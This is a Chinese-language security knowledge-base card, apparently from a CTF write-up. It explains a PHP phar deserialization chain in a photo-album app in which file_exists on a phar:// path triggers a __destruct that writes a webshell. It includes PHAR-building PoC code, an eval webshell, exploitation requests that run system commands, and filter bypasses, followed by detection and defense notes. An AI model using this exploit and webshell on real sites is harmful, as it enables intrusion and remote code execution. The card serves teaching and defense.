---
id: web-php-deserialization-phar-file-exists-destruct-logfile-webshell
title: PHP 相册 PicManager phar 反序列化：get_pic 的 file_exists($pic) 接收 phar:// 触发，__destruct fopen/fwrite 用对象属性控制路径与内容写 WebShell
type: scenario
domain: web
path: web/php/deserialization
technique: phar-file-exists-destruct-logfile-webshell
tags:
- php
- phar
- deserialization
- pop-chain
- destruct
- file-exists
- file-write
- webshell
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1398
  verified_at: '2026-12-19T23:18:48+08:00'
  notes: 已对照原文及 img/01-08 核对：index.php（swp 泄露、get_pic($_GET['pic'])、PicManager 沙箱目录 sandbox/md5(REMOTE_ADDR)）、PicManager 源码（get_pic 无校验的 file_exists($picname) 与 file_get_contents、upload_pic 仅判末 4 位后缀并按 md5(原名)+后缀命名、__destruct fopen(...,'a') 把 actions 写入 current_dir/logfile）及 exp（改 .gif 后缀上传 + phar:// 触发）均与原文一致；原文 exp 未写出私有属性 $logfile/$actions 的赋值，卡内已注明按源码逻辑补全并标 confidence medium；原文未给受影响版本，affected_versions 为空正确；dedup top 候选均为不同类/不同链 phar 卡。
url: /docs/web/php/deserialization/web-php-deserialization-phar-file-exists-destruct-logfile-webshell/
draft: false
kb_aliases:
- phar file_exists 触发 __destruct 写 webshell
- PicManager __destruct 写日志 webshell
- 相册 get_pic phar 反序列化
- phar metadata __destruct fopen fwrite 任意文件写
- swp 源码泄露 相册 反序列化
---

## 一句话结论

一个按客户端 IP 分沙箱目录的 PHP 相册里，上传接口只允许 `.jpg/.png/.gif`、读取接口 `?act=get&pic=` 把用户输入直接交给 `file_exists($picname)` 再 `file_get_contents($picname)`；`PicManager::__destruct()` 又会把对象属性 `$actions` 逐行 `fwrite` 到 `$this->current_dir.'/'.$this->logfile`。攻击者把带恶意 metadata 的 PHAR 改名 `.gif` 上传（落盘路径可预测：`sandbox/md5(IP)/md5(原名).gif`），再传 `pic=phar://…/xxx.gif`，`file_exists()` 解析 PHAR 触发 metadata 反序列化得到属性可控的 PicManager 对象；脚本结束时 `__destruct` 以 `fopen(...,"a")` 打开 Web 目录下的 `request.php` 并写入 `$actions` 中的 PHP 代码，访问即得 WebShell。

## 原理

- **入口与源码**：index.php 通过 `.swp` 交换文件泄露，核心为 `$manager=new PicManager('/var/www/html/sandbox/'.md5($_SERVER['REMOTE_ADDR']))`，`act=get` 时 `print $manager->get_pic($_GET['pic'])`，`act=upload` 调 `upload_pic()`。页面 `hello <REMOTE_ADDR>` 直接回显攻击者 IP，所以沙箱目录名 `md5(IP)` 可自行算出。
- **任意文件读 + phar 触发点**：`get_pic($picname)` 无任何路径校验：`if(!file_exists($picname)) return '';` 之后 `file_get_contents($picname)`。这既能直接读源码（`?act=get&pic=PicManager.php`），也是 phar 触发点：`$picname` 以 `phar://` 开头时，`file_exists()` 走 PHP 流包装器解析 PHAR 容器，对 manifest metadata 调用 `php_var_unserialize()`（PHP 5/7 的自动反序列化行为）。
- **上传不挡 PHAR**：`upload_pic()` 只看 `substr($_FILES['file']['name'], -4)` 是否在 `['.jpg','.png','.gif']`，然后 `$newname = md5($file).substr($file,-4)` 存进 `current_dir`。PHAR 靠 stub 的 `__HALT_COMPILER();` 识别、不看扩展名，所以本地 `phar.readonly=0` 生成 `shell.phar` 后改名 `x.gif` 就能上传；落盘路径由 md5(原文件名) 决定，且 `pics()` 会把带完整路径的文件名输出到页面，可确定 `phar://` 地址。
- **gadget（__destruct 日志写）**：`PicManager::__destruct()` 执行 `$fp=fopen($this->current_dir.'/'.$this->logfile,"a"); foreach($this->actions as $act){ fwrite($fp,$act."\n"); } fclose($fp);`。反序列化对象时 `$current_dir`、私有 `$logfile`、私有 `$actions` 都可被改写：把 current_dir 指向自己的 Web 可访问沙箱目录、logfile 设为 `request.php`、actions 设为含 `<?php eval(...) ?>` 的数组，析构时就把代码追加写进 `request.php`。
- **为什么成立**：`file_exists()` 触发 phar 元数据反序列化不需要任何 `unserialize()` 调用；`__destruct` 在请求结束对象销毁时必然执行；写路径与写内容都来自对象属性且无过滤 → 任意路径文件写 → WebShell。原文自述最终访问 `…/sandbox/<md5>/request.php` 拿到 flag。
- **原文缺口**：文章的 exp 只写了 `new PicManager(沙箱路径)` 与 `setMetadata($o)`（类体以 `...` 省略），没有展开私有属性 `$logfile/$actions` 的赋值；按类源码默认值 `request.log` 与 `[]` 并不会生成 `request.php`，需在生成 payload 时用 `ReflectionProperty` 或改写序列化串设置私有属性（本卡按源码逻辑补全）。原文正文引用的上传截图 `12_1.png` 不在图片集中，故 confidence 取 medium。

## 触发条件

- PHP 5/7 环境（`phar://` 元数据自动反序列化；PHP 8 起不再自动反序列化，此链失效），`phar.readonly=0` 仅攻击者本地生成 PHAR 时需要，目标不需要。
- 存在可上传任意内容到图片后缀文件的点，且落盘路径可预测或可枚举（本例 md5(原名).gif + 页面列出）。
- 代码把用户可控路径传给 `file_exists()` 等 phar-aware 文件函数（本例 `get_pic($_GET['pic'])`）。
- 存在可达文件写的魔术方法（本例 `__destruct` 的 fopen/fwrite），且路径/内容由对象属性控制。
- Web 目录可写。

## 利用步骤

1. 用 `.swp` 交换文件（如 `index.php.swp`）泄露 index.php 源码，看到 `PicManager` 构造与 `act=get&pic=` 入口。
2. 请求 `?act=get&pic=PicManager.php` 读类源码，确认 `get_pic` 无过滤、`__destruct` 写日志、上传命名 md5(原名)+后 4 位、沙箱目录为 `sandbox/md5(REMOTE_ADDR)`。
3. 本地用 `php -d phar.readonly=0` 生成 PHAR：stub `<?php __HALT_COMPILER(); ?>`，metadata 为 PicManager 对象，设置 `current_dir=/var/www/html/sandbox/<md5(IP)>`、`logfile=request.php`、`actions=['<?php @eval($_POST[0]);?>']`（私有属性用 ReflectionProperty 赋值）。
4. 把 PHAR 改名为 `x.gif` 上传（文件名末 4 位是 .gif 即通过），得到路径 `<sandbox>/<md5('x.gif')>.gif`。
5. 请求 `?act=get&pic=phar:///var/www/html/sandbox/<md5(IP)>/<md5('x.gif')>.gif`：`file_exists` 解析 PHAR → 反序列化出 PicManager 对象 → 请求结束 `__destruct` 把 actions 追加写入 `<sandbox>/request.php`。
6. 访问 `http://target/sandbox/<md5(IP)>/request.php` 并用 POST `0=system('cat /f*');` 执行命令拿 flag。

## PoC

```php
<?php
class PicManager{
    private $current_dir;
    private $whitelist=['.jpg','.png','.gif'];
    private $logfile='request.php';                    // __destruct 拼进 current_dir 的文件名
    private $actions=['<?php @eval($_POST[0]);?>'];    // __destruct 逐行写入的内容
    public function __construct($dir){ $this->current_dir=$dir; }
}
$phar=new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('te.txt','asd');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$o=new PicManager('/var/www/html/sandbox/'.md5('<ATTACKER_IP>'));
// 实际生成时需改写私有属性（如用 ReflectionProperty 把 logfile 设为 request.php、actions 设为 PHP 代码）
$phar->setMetaData($o);
$phar->stopBuffering();
// 生成后：mv shell.phar x.gif → 上传
```

```text
# 触发：file_exists() 解析 phar 流并反序列化 metadata
GET /?act=get&pic=phar:///var/www/html/sandbox/<md5(IP)>/<md5('x.gif')>.gif

# __destruct 写出的 shell 被访问执行
POST /sandbox/<md5(IP)>/request.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

0=system('cat /f*');
```

## 变体与关联

- **同类 phar 触发链**：file_exists 直触 metadata 反序列化见 [[web-php-deserialization-phar-file-exists-destruct-tostring-get-file-get-contents]]，上传图片 + phar:// 读数 POP 链见 [[web-php-deserialization-phar-read-uploaded-image-pop-chain]]，`fileowner()` 冷门触发见 [[web-php-deserialization-fileowner-phar-trigger-photogallery]]。
- **同类 __destruct 写 WebShell 链**：直接 unserialize 入口 + FileLogger 写文件见 [[web-php-deserialization-pop-filelogger-webshell]]；本卡入口改为 `file_exists(phar://)`、sink 换成 PicManager 的 fopen/fwrite 日志写。
- **其他可触发函数**：原文列出的 phar-aware 函数表包括 file_exists、file_get_contents、file_put_contents、fopen、is_dir、is_file、is_link、is_readable、is_writable、parse_ini_file、copy、unlink、stat、readfile、filemtime、filegroup、fileinode、fileowner、fileperms、filesize、filetype、filectime、fileatime、is_executable 等，可替换 `file_exists`。
- **写 WebShell 的兜底**：若 `actions` 内容被过滤 `<?php`，可用短标签 `<?=`、`.user.ini`、或把 logfile 指向可包含文件。
- **边界**：PHP 8 目标 metadata 不自动反序列化（需另一处 `unserialize(manifest)` 或换版本）；`phar://` 被路径前缀/realpath 校验拦截，或 Web 目录不可写时失败。

## 检测与防御

- **检测**：请求参数出现 `phar://`（尤其拼在 `pic`/`file`/`path` 类参数）；上传文件名载荷为 PHAR（内容含 `__HALT_COMPILER` 或非图片字节）；`sandbox`/上传目录出现新增 `.php` 文件；页面中出现 `.swp` 等交换/备份文件。
- **防御**：对 `get_pic` 这类路径参数做白名单（只允许当前目录下合法的图片文件名，拼接绝对路径后 realpath 前缀校验并拒绝 `://`）；上传文件强制重编码为真实图片、文件名服务端随机生成；不要用用户可控属性拼路径写日志，日志目录放到 Web 根外；生产禁止 `.swp`/备份文件落 Web 目录；升级到 PHP 8 使 phar metadata 不再自动反序列化（仍应清掉反序列化思想与魔术方法风险）。
- **响应**：删除 Web 目录内未知 php 文件；排查 `__destruct`/`__wakeup` 中所有文件写 sink。
